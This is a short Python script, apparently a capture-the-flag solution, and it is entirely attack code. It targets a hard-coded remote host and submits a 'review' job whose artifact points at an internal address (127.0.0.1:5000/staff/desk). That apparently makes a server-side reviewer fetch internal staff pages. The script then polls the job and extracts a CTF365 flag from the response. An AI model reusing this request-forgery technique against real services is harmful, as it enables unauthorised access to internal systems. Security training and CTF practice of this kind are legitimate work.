import json, time, sys, re
import urllib.request, urllib.error

B = 'http://89.108.127.99:8099'
TEXT = sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:5000/staff/desk'


def req(method, path, body=None):
    data = None
    h = {}
    if body is not None:
        data = json.dumps(body).encode()
        h['Content-Type'] = 'application/json'
    r = urllib.request.Request(B + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


st, b = req('POST', '/api/reviews', {'reference': 'INC-2610-047', 'url': '/staff/auth?continue=%2Fstaff%2Fdesk'})
print('register', st, b[:160])
if st not in (200, 201, 202):
    sys.exit(1)
rid = json.loads(b)['receipt'].split('/')[-1]
st2, b2 = req('POST', f'/api/reviews/{rid}/artifact', {'text': TEXT})
print('artifact POST в queued:', st2, b2[:160])
t0 = time.time()
last = None
while time.time() - t0 < 140:
    st, b = req('GET', '/api/reviews/' + rid)
    d = json.loads(b)
    s = d.get('status')
    if s != last:
        print(f't={time.time()-t0:5.1f} status={s} artifact={str(d.get("artifact"))[:120]}')
        last = s
    if s in ('done', 'error'):
        print('FINAL:', json.dumps(d, ensure_ascii=False)[:1500])
        break
    time.sleep(1)
for m in re.findall(rb'CTF365\{[^}]{1,200}\}', b):
    print('FLAG:', m.decode())
print('DONE')
